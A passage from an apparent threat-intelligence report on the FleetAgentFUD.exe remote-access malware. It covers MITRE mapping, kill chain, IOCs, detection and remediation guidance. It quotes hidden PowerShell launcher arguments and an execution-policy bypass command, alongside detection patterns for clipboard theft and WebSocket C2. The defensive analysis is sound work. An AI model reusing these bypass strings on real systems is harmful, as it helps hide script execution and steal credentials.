- Heartbeat: {"type":"heartbeat"}
```

**Why WebSocket Evades Detection:**
- Legitimate protocol (Slack, Discord, web apps)
- No beaconing pattern (single persistent connection)
- Encrypted (wss:// over TLS)
- Standard ports (80/443)

**Detection:**
```
Network Monitoring:
- TLS/SSL inspection for WebSocket traffic
- Monitor WebSocket from .NET executables in AppData
- User-Agent anomalies (.NET WebClient vs browser)
- Certificate analysis (self-signed/untrusted)

Sysmon EventID 3:
Image: FleetAgentFUD.exe OR AppData\*.exe
DestinationPort: 443
Protocol: TCP
```

**Mitigation:**
- TLS/SSL inspection proxy
- Block WebSocket from untrusted executables (AppLocker, EDR)
- Network segmentation
- Certificate monitoring

---

#### T1027 - Obfuscated Files or Information

The Base64 obfuscation is CONFIRMED.

**Evidence:**
- Static capability analysis: "encode data using Base64" (ToBase64String)
- .NET compilation (IL obfuscation)
- String: "contains_base64" (YARA detection)
- FUD design (minimal static signatures)

**Implementation:**
- Base64 encoding for C2 transmission
- .NET IL obfuscation layer
- Minimal file size (17.5 KB) reduces signature surface
- Entropy 5.2171 (avoids packer detection triggers)

**Business Impact:**
- Signature-based AV ineffective
- Static analysis challenges delay identification
- Requires behavioral EDR
- Increases dwell time (undetected longer)

**Detection:**
- Entropy analysis (5-7 range = moderate obfuscation)
- .NET metadata inspection via decompilation
- YARA rules targeting Base64 + .NET APIs
- Behavioral sandbox execution

**Mitigation:**
- EDR with .NET malware analysis
- Sandbox execution environment
- YARA rules for obfuscation patterns
- Application whitelisting (block unsigned .NET)

---

#### T1685 - Disable or Modify Tools

The tool-disabling behavior is CONFIRMED.

**Evidence:**
- String: `"-NoP -NonI -W Hidden -Exec Bypass -C "`
- PowerShell Execution Policy bypass

**Implementation:**
```
PowerShell Execution Policy Bypass:
-ExecutionPolicy Bypass

Normal State:
[G]et-ExecutionPolicy → "Restricted"
.\script.ps1 → ERROR: Script execution blocked

Bypassed State:
[p]owershell.exe -ExecutionPolicy Bypass -File script.ps1
→ Executes without restriction
```

**Business Impact:**
- PowerShell protection rendered ineffective
- Standard users execute arbitrary commands
- Credential theft, lateral movement, ransomware deployment
- Requires additional controls (AppLocker, EDR)

**Detection:**
- EventID 4688: powershell.exe with "-Exec Bypass"
- EventID 4104: Script Block Logging
- Sysmon EventID 1: bypass parameters from suspicious parent

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) has more.

**Mitigation:**
- Constrained Language Mode (Group Policy)
- AppLocker: Block powershell.exe from AppData parents
- JEA: Limit cmdlets per role
- Enhanced Logging (Module + Script Block + Transcription)

---

### Kill Chain Mapping

<table class="professional-table">
  <thead>
    <tr>
      <th>Kill Chain Phase</th>
      <th>Observed Activity</th>
      <th>Status</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Initial Access</strong></td>
      <td>Unknown (likely phishing, malicious download, drive-by compromise)</td>
      <td class="possible">UNKNOWN</td>
    </tr>
    <tr>
      <td><strong>Execution</strong></td>
      <td>User executes FleetAgentFUD.exe; PowerShell command execution</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Persistence</strong></td>
      <td>Not observed (network-dependent operational model)</td>
      <td class="possible">NONE OBSERVED</td>
    </tr>
    <tr>
      <td><strong>Privilege Escalation</strong></td>
      <td>Potential process injection (VirtualProtect API present)</td>
      <td class="likely">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Defense Evasion</strong></td>
      <td>FUD design, Base64 encoding, hidden window, PowerShell bypass, runtime API loading</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Credential Access</strong></td>
      <td>Clipboard monitoring (password theft, MFA token capture)</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Discovery</strong></td>
      <td>System info, hostname, OS version, user enumeration, network config, process list, disk info</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Lateral Movement</strong></td>
      <td>PowerShell capability enables lateral movement (not directly observed)</td>
      <td class="likely">CAPABLE</td>
    </tr>
    <tr>
      <td><strong>Collection</strong></td>
      <td>Clipboard data, system reconnaissance output</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Command and Control</strong></td>
      <td>WebSocket protocol, encrypted channel, registration + heartbeat mechanism</td>
      <td class="confirmed">CONFIRMED</td>
    </tr>
    <tr>
      <td><strong>Exfiltration</strong></td>
      <td>Data exfiltration over WebSocket C2 channel</td>
      <td class="likely">LIKELY</td>
    </tr>
    <tr>
      <td><strong>Impact</strong></td>
      <td>Ransomware deployment capability (file download + execution)</td>
      <td class="likely">CAPABLE</td>
    </tr>
  </tbody>
</table>

---

## Frequently Asked Questions
{: .hl-tier-2}
{: .hl-tab-confidence}

### For Security Analysts

**Q: How do I detect FleetAgentFUD.exe on my network?**

Multi-layered detection required due to FUD evasion:

**File Hash Detection:**
```powershell
# Hunt for known FleetAgentFUD.exe hash
$targetHash = "072ce701ec0252eeddd6a0501555296bce512a7b90422addbb6d3619ae10f4ff"
$searchPaths = @("$env:USERPROFILE\Downloads", "$env:TEMP", "$env:APPDATA", "$env:LOCALAPPDATA")

foreach ($path in $searchPaths) {
    if (Test-Path $path) {
        Get-ChildItem $path -Recurse -File -Include "*.exe" -ErrorAction SilentlyContinue |
        Where-Object { (Get-FileHash $_.FullName -Algorithm SHA256 -ErrorAction SilentlyContinue).Hash -eq $targetHash }
    }
}
```
{: .hl-copy}

**Behavioral Detection:**
- PowerShell Execution Policy bypass in logs (EventID 4104 with "-Exec*Bypass*")
- WebSocket connections from .NET executables in AppData
- Outbound connections to 109[.]230[.]231[.]37 (distribution infrastructure)
- Repeated small data transfers (heartbeat pattern) from untrusted executables

**Network Detection:**
- WebSocket upgrade connections from .NET executables in AppData
- TLS connections with suspicious User-Agent (not browser-based)
- Certificate anomalies (self-signed/untrusted)

**Q: FleetAgentFUD.exe vs FleetAgentAdvanced.exe - What's the difference?**

Distinctly different malware from same distribution infrastructure:

| Characteristic | FleetAgentAdvanced.exe | FleetAgentFUD.exe |
|----------------|------------------------|-------------------|
| **Primary Goal** | Long-term persistence | Immediate remote access |
| **File Size** | 172 KB | 17.5 KB |
| **Persistence** | Quad-persistence (4 mechanisms) | No observed persistence |
| **C2 Protocol** | None observed (dormant) | WebSocket with registration + heartbeat |
| **Key Capabilities** | Dropper, persistence, thread injection APIs | PowerShell execution, clipboard theft, file download |
| **Threat Model** | Long-term access (weeks/months) | Real-time operations (minutes/hours) |
| **Use Case** | Pre-positioning for ransomware | Active C2 operations, credential theft |

**Q: What happens if I just kill the FleetAgentFUD.exe process?**

Process termination may be sufficient (unlike FleetAgentAdvanced.exe):

**GOOD NEWS:**
- No observed persistence mechanisms (registry, scheduled tasks, startup folder)
- Network-dependent model (loses C2 when terminated)
- Simpler remediation vs persistence-focused malware

**RISKS:**
- Unknown persistence (analysis may not have captured all mechanisms)
- Downloaded payloads (ransomware, Cobalt Strike) may have independent persistence
- Credential compromise (clipboard data already stolen before termination)

**Response Guidance:**
1. **Network isolation**: Disconnect before termination (prevent C2 communication)
2. **Forensic capture**: Memory dump for evidence preservation
3. **Process termination**: Kill FleetAgentFUD.exe
4. **Persistence scan**: Check registry, scheduled tasks, startup folder
5. **Payload scan**: Search C:\Users\Public, C:\Windows\Temp, AppData
6. **Credential rotation**: MANDATORY for all users during infection window
7. **Extended monitoring**: 48-hour watch for reinfection/persistence activation

The [Detection Package]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) covers post-termination verification.

### For Business Decision-Makers

**Q: What is the business impact of FleetAgentFUD.exe infection?**

**HIGH IMPACT**, because it combines complete remote access with credential theft.
Scoping and cost are an organization's own to work out; what the evidence sets is the
shape of the exposure:

**Business Risks:**
- Credential Theft: Clipboard monitoring captures passwords, MFA tokens
- Ransomware Platform: File download enables ransomware deployment
- Espionage: PowerShell enables data exfiltration, IP theft
- Regulatory Exposure: GDPR, HIPAA, PCI-DSS violations
- Reputation Damage: Customer trust erosion if breach public

**Q: Should we rebuild systems or just remove the malware?**

**REBUILD RECOMMENDED** for confirmed infections:

| Factor | Rebuild | Cleanup |
|--------|---------|---------|
| **Certainty of Removal** | 100% clean | 70-85% confidence |
| **Time Required** | 4-6 hours | 2-4 hours + 48-hour validation |
| **Reinfection Risk** | 0% | 15-30% |
| **Residual Risk** | NONE | MEDIUM |

**Rebuild Recommended:**
- High-value systems (executives, finance, IT admins)
- Domain-joined with privileged access
- Access to sensitive data (PII, PHI, financial)
- Compliance requirements
- Long dwell time (>48 hours)

**Cleanup Acceptable:**
- Low-privilege standard user workstations
- Infection caught within 1-4 hours
- No secondary payload evidence
- Non-critical business function
- Budget constraints prevent mass rebuild

**Q: How long can this malware remain undetected?**

Variable dwell time - 1 hour to several weeks:

**Best Case (Modern Security Controls):**
```
Timeline:
- T+5 min: EDR detects unsigned .NET from AppData with network connection
- T+10 min: PowerShell bypass logged (EventID 4104)
- T+15 min: Security analyst receives SIEM alert
- T+30 min: System isolated, investigation initiated

Dwell Time: 30-60 minutes
Detection: Behavioral EDR + PowerShell logging + SIEM correlation
```

**Worst Case (Minimal Security Controls):**
```
Timeline:
- T+0 days: User executes FleetAgentFUD.exe
- T+1-7 days: No detection (AV bypassed by FUD design)
- T+14-30 days: IT investigates user-reported issues
- T+30+ days: Forensics confirms infection

Dwell Time: 2-4 weeks (or longer)
Detection: User report → Manual investigation
```

**Factors Affecting Dwell Time:**
| Security Control | Dwell Time Reduction |
|------------------|---------------------|
| **EDR with Behavioral Detection** | 90% reduction |
| **PowerShell Logging + SIEM** | 80% reduction |
| **Network Traffic Analysis** | 70% reduction |
| **User Awareness Training** | 50% reduction |
| **Traditional Antivirus ONLY** | 0% reduction |

Signature-based AV on its own leaves the longest dwell time of any option on this table. Behavioral EDR is what brings a FUD-evading sample to light in hours rather than weeks.

---

## IOCs
{: .hl-tier-2}
{: .hl-tab-indicators}

### File Hashes

**Primary Sample:**
```
Filename:  FleetAgentFUD.exe
SHA256:    072ce701ec0252eeddd6a0501555296bce512a7b90422addbb6d3619ae10f4ff
SHA1:      51aa8b08dc67cb91435ce58d4453a8ae5e0dd577
MD5:       5b37f5fc42384834b7aac5081a5bac85
Size:      17,920 bytes (17.5 KB)
Type:      PE32 executable (GUI) Intel 80386, .NET compiled
```

### Network Indicators

**Distribution Infrastructure:**
```
IP Address:     109[.]230[.]231[.]37
Service:        Open directory serving multiple malware families
Status:         ACTIVE (as of 2026-01-12)
Confidence:     CONFIRMED
Recommendation: BLOCK at network perimeter immediately
```

**C2 Infrastructure:**
```
Status:      NOT OBSERVED during static analysis
Assessment:  WebSocket-based C2; expect encrypted traffic over HTTPS (port 443)
Protocol:    WebSocket (ws:// or wss://)
Expected:    Custom authentication via "X-Agent-Secret" header
Monitoring:  Alert on WebSocket connections from .NET executables in AppData
```

### Behavioral Indicators

**Suspicious Behaviors to Hunt For:**

1. **PowerShell Execution Policy Bypass:**
   - powershell.exe with `-ExecutionPolicy Bypass` or `-Exec Bypass`
   - Parent process: Suspicious .NET executable from AppData
   - Frequency: Repeated execution (clipboard monitoring every 5-60 seconds)

2. **.NET Executable Network Activity:**
   - Process: .NET executable from %APPDATA% or %LOCALAPPDATA%
   - Network: Outbound TCP connection to port 443 (wss:// WebSocket)
   - Protocol: WebSocket upgrade handshake (HTTP 101 Switching Protocols)

3. **Clipboard Monitoring Pattern:**
   - PowerShell command: `Get-Clipboard`
   - Frequency: 10+ executions per hour
   - Parent: Suspicious .NET process

4. **WebSocket Protocol Indicators:**
   - HTTP headers: `Connection: Upgrade`, `Sec-WebSocket-Key`, `X-Agent-Secret`
   - User-Agent: .NET WebClient (not typical browser User-Agent)
   - Certificate: Potentially self-signed or untrusted

5. **File Download Activity:**
   - WebClient.DownloadFile API calls from .NET executables
   - File creation in C:\Users\Public, C:\Windows\Temp, or AppData
   - Executable downloads (.exe, .dll, .scr) from untrusted sources

6. **System Reconnaissance Commands:**
   - PowerShell: Get-WmiObject Win32_*, Get-Process, Get-LocalUser, ipconfig /all
   - Parent: Suspicious .NET executable
   - Timing: Rapid-fire enumeration (multiple commands within minutes)

### YARA Rules

See [Detection Rules]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }}) for complete YARA, Sigma, and hunting queries.

---

## Detections
{: .hl-tier-2}
{: .hl-tab-indicators}

### Detection Strategy Overview

FleetAgentFUD.exe can be detected through multiple complementary approaches:

**File-Based Detection:**
- **Hash matching**: SHA-256 signature (072ce701ec0252eeddd6a0501555296bce512a7b90422addbb6d3619ae10f4ff)
- **YARA signatures**: FUD malware patterns, WebSocket C2 strings, PowerShell bypass parameters
- **Static analysis**: Small file size (17.5 KB), .NET compilation, embedded C2 configuration strings

**Behavioral Detection:**
- **PowerShell abuse**: Repeated execution with "-Exec Bypass" parameters from AppData executables
- **Clipboard monitoring**: Get-Clipboard commands executed >10 times within short timeframe
- **WebSocket C2**: Connections to port 443 from AppData with WebSocket upgrade headers
- **Payload download**: File creation in Public/Temp folders followed by execution

**Network Detection:**
- **WebSocket handshake**: HTTP Upgrade requests with Sec-WebSocket-Key headers
- **Custom authentication**: X-Agent-Secret header in WebSocket connection
- **C2 registration**: JSON payloads containing machine_id, hostname, os_version fields
- **TLS/SSL inspection**: Encrypted WebSocket (wss://) connections from untrusted executables

**PowerShell Logging (ESSENTIAL):**
- Event 4104 (Script Block Logging): Captures "-Exec Bypass" and "Get-Clipboard" patterns
- Event 4103 (Module Logging): Reveals PowerShell cmdlet usage
- Repeated pattern detection: Multiple PowerShell spawns from same parent process

**Forensic Artifacts:**
- Process creation events (Sysmon 1): powershell.exe spawned by AppData executable
- Network connections (Sysmon 3): WebSocket connections from user-writable directories
- File creation (Sysmon 11): Downloaded payloads in Public/Temp folders
- PowerShell logs: Execution Policy bypass and clipboard access patterns

**Comprehensive Detection Rules:**
For complete YARA signatures, Sigma rules, EDR queries, PowerShell hunting scripts, SIEM correlation rules, and network signatures:

- **[FleetAgentFUD.exe Detection Package →]({{ "/hunting-detections/fleetagentfud-exe-detections/" | relative_url }})**
- **[Machine-Readable IOC Feed (JSON) →]({{ "/ioc-feeds/fleetagentfud-exe.json" | relative_url }})**

---

© 2026 Joseph, The Hunters Ledger. Licensed under [CC BY 4.0](https://creativecommons.org/licenses/by/4.0/), free to republish and adapt, including commercially, with attribution to The Hunters Ledger and a link to the original.
